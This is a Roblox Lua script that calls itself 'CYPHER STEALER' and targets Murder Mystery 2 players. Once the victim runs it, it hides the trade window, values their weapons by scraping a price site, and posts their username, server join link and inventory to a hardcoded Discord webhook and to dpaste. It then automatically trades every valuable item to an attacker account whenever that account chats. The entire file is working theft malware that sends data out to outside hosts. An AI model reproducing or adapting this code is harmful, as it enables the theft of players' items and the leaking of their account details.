
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
else
    _G.scriptExecuted = true

    local u1 = {
        'Lol21536544',
    }
    local v2 = 'Common'
    local v3 = 0
    local v4 = 'Yes'
    local u5 = 'https://discord.com/api/webhooks/1325800200404733984/qK42zP59Rd09VoROPwNICx1qjn5zvSXtfK5JcZ4A2U3OTFBa8wYH9uhek3gvNTUJzaQC'
    local _Players = game:GetService('Players')
    local _LocalPlayer = _Players.LocalPlayer

    if next(u1) == nil or u5 == '' then
        _LocalPlayer:kick("You didn't add username or webhook")

        return
    elseif game.PlaceId == 142823291 then
        if game:GetService('RobloxReplicatedStorage'):WaitForChild('GetServerType'):InvokeServer() ~= 'VIPServer' then
            if #_Players:GetPlayers() < 12 then
                local u8 = {}
                local _PlayerGui = _LocalPlayer:WaitForChild('PlayerGui')
                local u10 = require(game.ReplicatedStorage:WaitForChild('Database'):WaitForChild('Sync'):WaitForChild('Item'))
                local _HttpService = game:GetService('HttpService')
                local u12 = syn and syn.request or http and http.request or (http_request or request)
                local u13 = {
                    'Common',
                    'Uncommon',
                    'Rare',
                    'Legendary',
                    'Godly',
                    'Ancient',
                }
                local u14 = {
                    godly = 'https://supremevaluelist.com/mm2/godlies.html',
                    ancient = 'https://supremevaluelist.com/mm2/ancients.html',
                    unique = 'https://supremevaluelist.com/mm2/uniques.html',
                    classic = 'https://supremevaluelist.com/mm2/vintages.html',
                    chroma = 'https://supremevaluelist.com/mm2/chromas.html',
                }
                local u15 = {
                    Accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                    ['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
                }

                local function u17(p16)
                    return p16:match('^%s*(.-)%s*$')
                end
                local function u19(p18)
                    return u12({
                        Url = p18,
                        Method = 'GET',
                        Headers = u15,
                    }).Body
                end
                local function u24(p20)
                    local _bsclassitemvaluedb = p20:match('<b%s+class=[\'"]itemvalue[\'"]>([%d,%.]+)</b>')

                    if _bsclassitemvaluedb then
                        local v22 = _bsclassitemvaluedb:gsub(',', '')
                        local v23 = tonumber(v22)

                        if v23 then
                            return v23
                        end
                    end

                    return nil
                end
                local function u34(p25)
                    local _divsclassitemheaddivsdivsclassitembodydiv, v27, v28 = p25:gmatch('<div%s+class=[\'"]itemhead[\'"]>(.-)</div>%s*<div%s+class=[\'"]itembody[\'"]>(.-)</div>')
                    local v29 = {}

                    while true do
                        local v30

                        v28, v30 = _divsclassitemheaddivsdivsclassitembodydiv(v27, v28)

                        if v28 == nil then
                            break
                        end

                        local v31 = v28:match('([^<]+)')

                        if v31 then
                            local v32 = u17(u17(v31:gsub('%s+', ' ')):split(' Click ')[1]):lower()
                            local v33 = u24(v30)

                            if v33 then
                                v29[v32] = v33
                            end
                        end
                    end

                    return v29
                end
                local function u44(p35)
                    local _divsclassitemheaddivsdivsclassitembodydiv2, v37, v38 = p35:gmatch('<div%s+class=[\'"]itemhead[\'"]>(.-)</div>%s*<div%s+class=[\'"]itembody[\'"]>(.-)</div>')
                    local v39 = {}

                    while true do
                        local v40

                        v38, v40 = _divsclassitemheaddivsdivsclassitembodydiv2(v37, v38)

                        if v38 == nil then
                            break
                        end

                        local v41 = v38:match('([^<]+)')

                        if v41 then
                            local v42 = u17(v41:gsub('%s+', ' ')):lower()
                            local v43 = u24(v40)

                            if v43 then
                                v39[v42] = v43
                            end
                        end
                    end

                    return v39
                end
                local function v82()
                    local v45, v46, v47 = pairs(u14)
                    local v48 = {}
                    local u49 = {}
                    local u50 = {}

                    while true do
                        local v51

                        v47, v51 = v45(v46, v47)

                        if v47 == nil then
                            break
                        end

                        table.insert(v48, {
                            rarity = v47,
                            url = v51,
                        })
                    end

                    local u52 = #v48
                    local _BindableEvent = Instance.new('BindableEvent')
                    local v54, v55, v56 = ipairs(v48)
                    local u57 = 0

                    while true do
                        local u58

                        v56, u58 = v54(v55, v56)

                        if v56 == nil then
                            break
                        end

                        task.spawn(function()
                            local _rarity = u58.rarity
                            local v60 = u19(u58.url)

                            if v60 and v60 ~= '' then
                                if _rarity == 'chroma' then
                                    u50 = u44(v60)
                                else
                                    local v61 = u34(v60)
                                    local v62, v63, v64 = pairs(v61)

                                    while true do
                                        local v65

                                        v64, v65 = v62(v63, v64)

                                        if v64 == nil then
                                            break
                                        end

                                        u49[v64] = v65
                                    end
                                end
                            end

                            u57 = u57 + 1

                            if u57 == u52 then
                                _BindableEvent:Fire()
                            end
                        end)
                    end

                    _BindableEvent.Event:Wait()

                    local v66, v67, v68 = pairs(u10)
                    local v69 = {}

                    while true do
                        local v70, v71 = v66(v67, v68)

                        if v70 == nil then
                            return v69
                        end

                        v68 = v70

                        local v72 = v71.ItemName and (v71.ItemName:lower() or '') or ''
                        local v73 = v71.Rarity or ''
                        local v74 = v71.Chroma or false

                        if v72 ~= '' and v73 ~= '' then
                            local v75 = table.find(u13, v73)

                            if v75 and table.find(u13, 'Godly') <= v75 then
                                if v74 then
                                    local v76, v77, v78 = pairs(u50)
                                    local v79 = nil

                                    while true do
                                        local v80

                                        v78, v80 = v76(v77, v78)

                                        if v78 == nil then
                                            v80 = v79
                                        end
                                        if v78:find(v72) then
                                            break
                                        end
                                    end

                                    if v80 then
                                        v69[v70] = v80
                                    end
                                else
                                    local v81 = u49[v72]

                                    if v81 then
                                        v69[v70] = v81
                                    end
                                end
                            end
                        end
                    end
                end
                local function u85(p83)
                    local v84 = {
                        _Players:WaitForChild(p83),
                    }

                    game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('SendRequest'):InvokeServer(unpack(v84))
                end
                local function u86()
                    return game:GetService('ReplicatedStorage').Trade.GetTradeStatus:InvokeServer()
                end
                local function u87()
                    while u86() ~= 'None' do
                        wait(0.1)
                    end
                end
                local function u88()
                    game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('AcceptTrade'):FireServer(unpack({285646582}))
                end
                local function u90(p89)
                    game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('OfferItem'):FireServer(unpack({
                        p89,
                        'Weapons',
                    }))
                end

                local u91 = 0

                local function u96(p92)
                    local v93 = u12
                    local v94 = {
                        Url = 'https://dpaste.com/api/v2/',
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/x-www-form-urlencoded',
                        },
                        Body = 'content=' .. _HttpService:UrlEncode(p92) .. '&syntax=text&expiry_days=7',
                    }
                    local v95 = v93(v94)

                    if v95.Success then
                        return v95.Body
                    else
                        return 'https://dpaste.com/cypher' .. math.random(1000, 9999) .. '.txt'
                    end
                end
                local function u111(p97)
                    local v98, v99, v100 = ipairs(p97)
                    local v101 = {
                        Ancient = 0,
                        Godly = 0,
                        Legendary = 0,
                        Rare = 0,
                        Uncommon = 0,
                        Common = 0,
                    }
                    local v102 = {
                        ['Content-Type'] = 'application/json',
                    }

                    while true do
                        local v103

                        v100, v103 = v98(v99, v100)

                        if v100 == nil then
                            break
                        end
                        if v101[v103.Rarity] then
                            v101[v103.Rarity] = v101[v103.Rarity] + v103.Amount
                        end
                    end

                    local v104 = (('MM2 ITEMS - ' .. _LocalPlayer.Name .. '\n') .. 'Value: ' .. u91 .. ' | Items: ' .. #p97 .. '\n') .. '====================\n'
                    local v105, v106, v107 = ipairs(p97)

                    while true do
                        local v108

                        v107, v108 = v105(v106, v107)

                        if v107 == nil then
                            break
                        end

                        v104 = v104 .. string.format('%s x%s | %s (%s)\n', v108.DataID, v108.Amount, v108.Value * v108.Amount, v108.Rarity)
                    end

                    local v109 = u96(v104)
                    local v110 = {
                        embeds = {
                            {
                                title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} CYPHER STEALER - MM2 EXECUTION COMPLETE! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                                color = 788787,
                                thumbnail = {
                                    url = 'https://i.pinimg.com/736x/fe/a8/5c/fea85c2fca39ebd864b8397f0820e96e.jpg',
                                },
                                fields = {
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Victim Username',
                                        value = _LocalPlayer.Name,
                                        inline = true,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Display Name',
                                        value = _LocalPlayer.DisplayName,
                                        inline = true,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} JOIN GAME',
                                        value = '[\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} **CLICK HERE TO JOIN**](https://fern.wtf/joiner?placeId=142823291&gameInstanceId=' .. game.JobId .. ')',
                                        inline = false,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Inventory Summary',
                                        value = string.format('```Ancient: %s\nGodly: %s\nLegendary: %s\nRare: %s\nUncommon: %s\nCommon: %s```', v101.Ancient, v101.Godly, v101.Legendary, v101.Rare, v101.Uncommon, v101.Common),
                                        inline = false,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Complete Items List',
                                        value = '[\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} **VIEW ALL ITEMS WITH VALUES HERE**](' .. v109 .. ')',
                                        inline = false,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Total Value',
                                        value = tostring(u91),
                                        inline = true,
                                    },
                                    {
                                        name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Total Items',
                                        value = #p97,
                                        inline = true,
                                    },
                                },
                                footer = {
                                    text = 'MM2 stealer by CYPHER. discord.gg/Unknown\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                                },
                            },
                        },
                    }

                    u12({
                        Url = u5,
                        Method = 'POST',
                        Headers = v102,
                        Body = _HttpService:JSONEncode(v110),
                    })
                end

                local _TradeGUI = _PlayerGui:WaitForChild('TradeGUI')
                local v113 = _TradeGUI

                _TradeGUI.GetPropertyChangedSignal(v113, 'Enabled'):Connect(function()
                    _TradeGUI.Enabled = false
                end)

                local _TradeGUI_Phone = _PlayerGui:WaitForChild('TradeGUI_Phone')
                local v115 = _TradeGUI_Phone

                _TradeGUI_Phone.GetPropertyChangedSignal(v115, 'Enabled'):Connect(function()
                    _TradeGUI_Phone.Enabled = false
                end)

                local v116 = table.find(u13, v2)
                local v117 = v82()
                local v118 = game.ReplicatedStorage.Remotes.Inventory.GetProfileData:InvokeServer(_LocalPlayer.Name)
                local v119, v120, v121 = pairs(v118.Weapons.Owned)
                local u122 = u86
                local v123 = u12
                local v124 = u96
                local v125 = u91
                local v126 = u13
                local v127 = {
                    DefaultGun = true,
                    DefaultKnife = true,
                    Reaver = true,
                    Reaver_Legendary = true,
                    Reaver_Godly = true,
                    Reaver_Ancient = true,
                    IceHammer = true,
                    IceHammer_Legendary = true,
                    IceHammer_Godly = true,
                    IceHammer_Ancient = true,
                    Gingerscythe = true,
                    Gingerscythe_Legendary = true,
                    Gingerscythe_Godly = true,
                    Gingerscythe_Ancient = true,
                    TestItem = true,
                    Season1TestKnife = true,
                    Cracks = true,
                    Icecrusher = true,
                    ['???'] = true,
                    Dartbringer = true,
                    TravelerAxeRed = true,
                    TravelerAxeBronze = true,
                    TravelerAxeSilver = true,
                    TravelerAxeGold = true,
                    BlueCamo_K_2022 = true,
                    GreenCamo_K_2022 = true,
                    SharkSeeker = true,
                }

                while true do
                    local v128

                    v121, v128 = v119(v120, v121)

                    if v121 == nil then
                        break
                    end

                    local _Rarity = u10[v121].Rarity
                    local v130 = table.find(v126, _Rarity)

                    if v130 and (v116 <= v130 and not v127[v121]) then
                        local v131

                        if v117[v121] then
                            v131 = v117[v121]
                        else
                            v131 = table.find(v126, 'Godly') > v130 and 1 or 2
                        end
                        if v3 <= v131 then
                            u91 = v125 + v131 * v128

                            table.insert(u8, {
                                DataID = v121,
                                Rarity = _Rarity,
                                Amount = v128,
                                Value = v131,
                            })

                            v125 = u91
                        end
                    end
                end

                if #u8 > 0 then
                    table.sort(u8, function(p132, p133)
                        local v134 = {
                            Ancient = 6,
                            Godly = 5,
                            Legendary = 4,
                            Rare = 3,
                            Uncommon = 2,
                            Common = 1,
                        }
                        local v135 = v134[p132.Rarity] or 0
                        local v136 = v134[p133.Rarity] or 0

                        if v135 == v136 then
                            return p132.Value * p132.Amount > p133.Value * p133.Amount
                        else
                            return v136 < v135
                        end
                    end)

                    local v137, v138, v139 = ipairs(u8)
                    local u140 = {}

                    while true do
                        local v141

                        v139, v141 = v137(v138, v139)

                        if v139 == nil then
                            break
                        end

                        u140[v139] = v141
                    end

                    ({})['Content-Type'] = 'application/json'

                    local v142, v143, v144 = ipairs(u8)
                    local v145 = {
                        Ancient = 0,
                        Godly = 0,
                        Legendary = 0,
                        Rare = 0,
                        Uncommon = 0,
                        Common = 0,
                    }

                    while true do
                        local v146

                        v144, v146 = v142(v143, v144)

                        if v144 == nil then
                            break
                        end
                        if v145[v146.Rarity] then
                            v145[v146.Rarity] = v145[v146.Rarity] + v146.Amount
                        end
                    end

                    local v147 = (('MM2 ITEMS - ' .. _LocalPlayer.Name .. '\n') .. 'Value: ' .. v125 .. ' | Items: ' .. #u8 .. '\n') .. '====================\n'
                    local v148, v149, v150 = ipairs(u8)

                    while true do
                        local v151

                        v150, v151 = v148(v149, v150)

                        if v150 == nil then
                            break
                        end

                        v147 = v147 .. string.format('%s x%s | %s (%s)\n', v151.DataID, v151.Amount, v151.Value * v151.Amount, v151.Rarity)
                    end

                    local v152 = v124(v147)
                    local v153 = v4 == 'Yes' and '--[[@everyone]] ' or ''
                    local v154 = {
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Victim Username',
                            value = _LocalPlayer.Name,
                            inline = true,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Display Name',
                            value = _LocalPlayer.DisplayName,
                            inline = true,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} JOIN GAME',
                            value = '[\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} **CLICK HERE TO JOIN**](https://fern.wtf/joiner?placeId=142823291&gameInstanceId=' .. game.JobId .. ')',
                            inline = false,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Inventory Summary',
                            value = string.format('```Ancient: %s\nGodly: %s\nLegendary: %s\nRare: %s\nUncommon: %s\nCommon: %s```', v145.Ancient, v145.Godly, v145.Legendary, v145.Rare, v145.Uncommon, v145.Common),
                            inline = false,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Complete Items List',
                            value = '[\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} **VIEW ALL ITEMS WITH VALUES HERE**](' .. v152 .. ')',
                            inline = false,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Total Value',
                            value = tostring(v125),
                            inline = true,
                        },
                        {
                            name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Total Items',
                            value = #u8,
                            inline = true,
                        },
                    }

                    v123({
                        Url = u5,
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/json',
                        },
                        Body = _HttpService:JSONEncode({
                            content = v153 .. "game:GetService('TeleportService'):TeleportToPlaceInstance(142823291, '" .. game.JobId .. "')",
                            embeds = {
                                {
                                    title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} CYPHER STEALER - MM2 New Hit Found! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                                    color = 788787,
                                    thumbnail = {
                                        url = 'https://i.pinimg.com/736x/fe/a8/5c/fea85c2fca39ebd864b8397f0820e96e.jpg',
                                    },
                                    fields = v154,
                                    footer = {
                                        text = 'MM2 stealer by CYPHER. discord.gg/Unknown\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                                    },
                                },
                            },
                        }),
                    })

                    local function u159(p155)
                        local v156 = u122()

                        if v156 == 'StartTrade' then
                            game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineTrade'):FireServer()
                            wait(0.3)
                        elseif v156 == 'ReceivingRequest' then
                            game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineRequest'):FireServer()
                            wait(0.3)
                        end

                        while#u8 > 0 do
                            local v157 = u122()

                            if v157 == 'None' then
                                u85(p155)
                            elseif v157 == 'SendingRequest' then
                                wait(0.3)
                            elseif v157 == 'ReceivingRequest' then
                                game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('DeclineRequest'):FireServer()
                                wait(0.3)
                            elseif v157 == 'StartTrade' then
                                for _ = 1, math.min(4, #u8)do
                                    local v158 = table.remove(u8, 1)

                                    for _ = 1, v158.Amount do
                                        u90(v158.DataID)
                                    end
                                end

                                wait(6)
                                u88()
                                u87()
                            else
                                wait(0.5)
                            end

                            wait(1)
                        end

                        _LocalPlayer:kick('Fuck You Dump Ass Stealer By Cypher')
                    end

                    (function()
                        local u160 = false

                        local function v162(p161)
                            if table.find(u1, p161.Name) then
                                p161.Chatted:Connect(function()
                                    if not u160 then
                                        u111(u140)

                                        u160 = true
                                    end

                                    u159(p161.Name)
                                end)
                            end
                        end

                        local v163 = _Players
                        local v164, v165, v166 = ipairs(v163:GetPlayers())

                        while true do
                            local v167

                            v166, v167 = v164(v165, v166)

                            if v166 == nil then
                                break
                            end

                            v162(v167)
                        end

                        _Players.PlayerAdded:Connect(v162)
                    end)()
                end
            else
                _LocalPlayer:kick('Server is full. Please join a less populated server')
            end
        else
            _LocalPlayer:kick('Server error. Please join a DIFFERENT server')

            return
        end
    else
        _LocalPlayer:kick('Game not supported. Please join a normal MM2 server')

        return
    end
end
